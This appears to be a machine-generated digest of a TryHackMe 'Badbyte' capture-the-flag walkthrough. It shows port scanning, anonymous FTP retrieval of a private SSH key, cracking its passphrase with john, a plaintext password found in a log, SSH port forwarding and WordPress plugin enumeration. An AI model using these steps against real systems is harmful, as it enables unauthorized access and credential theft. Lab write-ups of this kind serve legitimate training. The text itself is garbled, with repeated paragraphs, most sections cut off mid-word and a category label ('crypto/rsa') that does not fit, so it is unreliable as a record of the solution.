# Badbyte

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D3FA9421262298FF`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Badbyte.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Badbyte.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Nmap is a free open source tool, employed to discover hosts and services on a computer network by sending packets and analyzing the retrieved responses. In this task nmap will be used to enumerate open ports and what services are running on machine. Check out the Nmap room for more on this! Nmap Flag Example Description p nmap -p 21 {target_ip} Port scan for port 21 p- nmap -p- {target_ip} Port scan all ports Pn nmap -Pn {target_ip} Disable host discovery. Port scan only. A nmap -A {target_ip} Enables OS detection, version detection, script scanning, and traceroute sC nmap -sC {target_ip} Scan with default NSE scripts. Considered useful for discovery and safe sV nmap -sV 10.10.237.

## Concept

Nmap is a free open source tool, employed to discover hosts and services on a computer network by sending packets and analyzing the retrieved responses. In this task nmap will be used to enumerate open ports and what services are running on machine. Check out the Nmap room for more on this! Nmap Flag Example Description p nmap -p 21 {target_ip} Port scan for port 21 p- nmap -p- {target_ip} Port scan all ports Pn nmap -Pn {target_ip} Disable host discovery. Port scan only. A nmap -A {target_ip} Enables OS detection, version detection, script scanning, and traceroute sC nmap -sC {target_ip} Scan with default NSE scripts. Considered useful for discovery and safe sV nmap -sV 10.10.237.

## Objective

Reproduce the documented solution for Badbyte and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Foothold
- Foothold (command 2)
- Port Forwarding

## Tools

nmap, python, file, john, docker

## Phases

### recon: Reconnaissance

Nmap is a free open source tool, employed to discover hosts and services on a computer network by sending packets and analyzing the retrieved responses. In this task nmap will be used to enumerate open ports and what services are running on machine. Check out the Nmap room for more on this! Nmap Flag Example Description p nmap -p 21 {target_ip} Port scan for port 21 p- nmap -p- {target_ip} Port scan all ports Pn nmap -Pn {target_ip} Disable host discovery. Port scan only. A nmap -A 10.10.2

**Expected:** some error with rustscan because nmap version7.93 is needed

┌──(kali㉿kali)-[~]
└─$ sudo rustscan -a {target_ip}
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Please contribute more quotes to our GitHub https://github.com/rustscan/rustscan

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open {target_ip}:22
Open {target_ip}:30024
[~] Starting Scr
...
┌──(kali㉿kali)-[~]
└─$ nmap -A -p 30024 {target_ip} -vv -Pn -sC   
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may be slower.
Starting Nmap 7.92 ( https://nm

### exploitation: Foothold

John the Ripper is an Open Source password security auditing and password recovery tool available for many operating systems. Check out the Crackthehash or Crackthehash2 for more hash cracking. To crack ssh private key first use ssh2john python script convert private key to hash (It comes with Kali Linux. Run locate ssh2john). python path/to/ssh2john.py privatekey > privatekey.hash Then use john to crack the hash. john privatekey.hash -w=/path/to/wordlist Crack the passphrase of the private key

Documented artifact:
┌──(kali㉿kali)-[~/Downloads]
└─$ cd hacker_vs_hacker/badbyte 
                                                                                                           
┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ ftp {target_ip} -p 30024
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
Name ({target_ip}:kali): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||15253|)
150 Here comes the directory listing.
-rw-r--r--    1 ftp      ftp          1743 Mar 23  2021 id_rsa
-rw-r--r--    1 ftp      ftp            78 Mar 23  2021 note.txt
226 Directory send OK.
ftp> mget *
mget id_rsa [anpqy?]? 
229 Entering Extended Passive Mode (|||16593|)
150 Opening BINARY mode data connection for id_rsa (1743 bytes).
100% |**************************************************************|  1743        7.38 MiB/s    00:00 ETA
226 Transfer com

### exploitation: Foothold (command 2)

John the Ripper is an Open Source password security auditing and password recovery tool available for many operating systems. Check out the Crackthehash or Crackthehash2 for more hash cracking. To crack ssh private key first use ssh2john python script convert private key to hash (It comes with Kali Linux. Run locate ssh2john). python path/to/ssh2john.py privatekey > privatekey.hash Then use john to crack the hash. john privatekey.hash -w=/path/to/wordlist Crack the passphrase of the private key

Documented artifact:
┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ ls
id_rsa  note.txt
                                                                                                           
┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ chmod 600 id_rsa
                                                                                                           
┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ ssh2john id_rsa > id_rsa.hash                            
                                                                                                           
┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash    
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 1 for all loaded hashes
Cost 2 (iteration count) is 2 for all loaded hashes
Will run 4 OpenMP

### analysis: Port Forwarding

According to Wikipedia SSH or Secure Shell is a cryptographic network protocol for operating network services securely over an unsecured network. Typical applications include remote command-line, login, and remote command execution, but any network service can be secured with SSH. Some important flags that will be used in this task are below. Flag Description i If you want to access a remote server using a private key. L For local port forwarding. Followed by local_port:remote_address:remote_por

**Expected:** ┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ ssh -i id_rsa errorcauser@{target_ip}
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:STfSircXTndy96+rP+DhdzypBYQbjn+n8C2IReY/Vl4.
This key is not known by any other names
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
Enter passphrase for key 'id_rsa': 
Welcome to Ubuntu 18.04.5 LTS (GNU/Linux 4.15.0-139-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Fri Sep 23 16:47:59 UTC 2022

  System load:  0.08               Processes:           95
  Usage of /:   23.2% of 18.57GB   Users logged in:     0
  Memory usage: 64%                IP address for eth0: {target_ip}
  Swap usage:   0%

0 packages can be updated.
0 of thes

### exploitation: Web Exploitation

Use nmap to scan for the vulnerability in the CMS that is running on the webserver. Nmap has a script that can find vulnerabilities in the CMS which used in this machine. Now that you have locally forwarded the port, the webserver is running on localhost and you can access it from your browser. In this task: Scan the internal web server and find vulnerable plugins using Nmap or the popular scanning tool for this CMS. Exploit the vulnerability either using metasploit or following any POC(proof of

**Expected:** http://127.0.0.1:8080/

BadByte

You're looking at me, but they are looking at you..

 BadByte
Proudly powered by WordPress. 

┌──(kali㉿kali)-[~]
└─$ sudo nmap -p 8080 --script http-wordpress-enum --script-args type="plugins",search-limit=1500 -vv 127.0.0.1  
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-23 13:33 EDT
NSE: Loaded 1 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 1) scan.
Initiating NSE at 13:33
Completed NSE at 13:33, 0.00s elapsed
Initiating SYN Stealth Scan at 13:33
Scanning localhost (127.0.0.1) [1 port]
Discovered open port 8080/tcp on 127.0.0.1
Completed SYN Stealth Scan at 13:33, 0.12s elapsed (1 total ports)
NSE: Script scanning 127.0.0.1.
NSE: Starting runlevel 1 (of 1) scan.
Initiating NSE at 13:33
Completed NSE at 13:34, 27.00s elapsed
Nmap scan report for localhost (127.0.0.1)
Host is up, received localhost-response (0.0041s latency).
Scanned at 2022-09-23 13:33:38 EDT for 27s

PORT     STATE SERVICE    REASON
8080/tcp open
...
┌──(kali㉿kali)-[~]
└─$ msfconsole   
                                                  

Unable to handle kernel NULL pointer dereference at virtual address 0xd34db33f

### privilege_escalation: Privilege Escalation

Passwords are a pretty simple concept and can be an effective way of protecting sensitive information. Ensuring that only people who know the "secret code" have access to a given resource helps to raise the bar for attackers attempting to gain illegitimate access. Passwords can definitely be lost or stolen though, especially when they are poorly protected. Sometimes the user may reuse the same password or they slightly change their password after a data breach. For example they may change it fro

```bash
cd /var
pwd
/var
ls
backups
cache
crash
ftp
lib
local
lock
log
mail
opt
run
snap
spool
tmp
www
cd log
ls
alternatives.log
amazon
apache2
apt
auth.log
aws114_ssm_agent_installation.log
bash.log
bootstrap.log
btmp
cloud-init-output.log
cloud-init.log
dist-upgrade
dpkg.log
faillog
installer
journal
kern.log
landscape
lastlog
mysql
syslog
tallylog
unattended-upgrades
vmware-network.1.log
vmware-network.2.log
vmware-network.3.log
vmware-network.4.log
vmware-network.5.log
vmware-network.6.log
vmware-network.7.log
vmware-network.log
vmware-vmsvc-root.1.log
vmware-vmsvc-root.2.log
vmware-vmsvc-root.3.log
vmware-vmsvc-root.log
vmware-vmtoolsd-root.log
vsftpd.log
wtmp
cat bash.log
Script started on 2021-03-23 21:05:06+0000
cth@badbyte:~$ whoami
cth
cth@badbyte:~$ date
Tue 23 Mar 21:05:14 UTC 2021
cth@badbyte:~$ suod su

Command 'suod' not found, did you mean:

  command 'sudo' from deb sudo
  command 'sudo' from deb sudo-ldap

Try: sudo apt install 

cth@badbyte:~$ G00dP@$sw0rd2020
G00dP@: command not found
cth@badbyte:~$ passwd
Changing password for cth.
(current) UNIX password:
<REDACTED_SECRET> new UNIX password:
<REDACTED_SECRET> new UNIX password:
<REDACTED_SECRET> password updated successfully
cth@badbyte:~$ ls
cth@badbyte:~$ cowsay "vim >>>>>>>>>>>>>>>>> nano"
 ____________________________
>>>>>>>>>>>>>>>> nano >
 ----------------------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
cth@badbyte:~$ cowsay " g = pi ^ 2 "
 ______________

 --------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
cth@badbyte:~$ cowsay "mooooooooooooooooooo"
 ______________________

 ----------------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
cth@badbyte:~$ exit

Script done on 2021-03-23 21:07:03+0000
```

**Expected:** ┌──(kali㉿kali)-[~]
└─$ cd /home/kali/Downloads/hacker_vs_hacker/badbyte 
                                                                                                           
┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ ls
id_rsa  id_rsa.hash  note.txt
                                                                                                           
┌──(kali㉿kali)-[~/Downloads/hacker_vs_hacker/badbyte]
└─$ ssh -i id_rsa -L 8080:127.0.0.1:80 cth@{target_ip}
Enter passphrase for key 'id_rsa': cupcake
cth@{target_ip}'s password:  <REDACTED_SECRET>
bind [127.0.0.1]:8080: Address already in use
channel_setup_fwd_listener_tcpip: cannot listen to port: 8080
Could not request local forwarding.
Welcome to Ubuntu 18.04.5 LTS (GNU/Linux 4.15.0-139-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Fri Sep 23 17:50:48 UTC 2022

  Sys

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Badbyte.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Badbyte.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
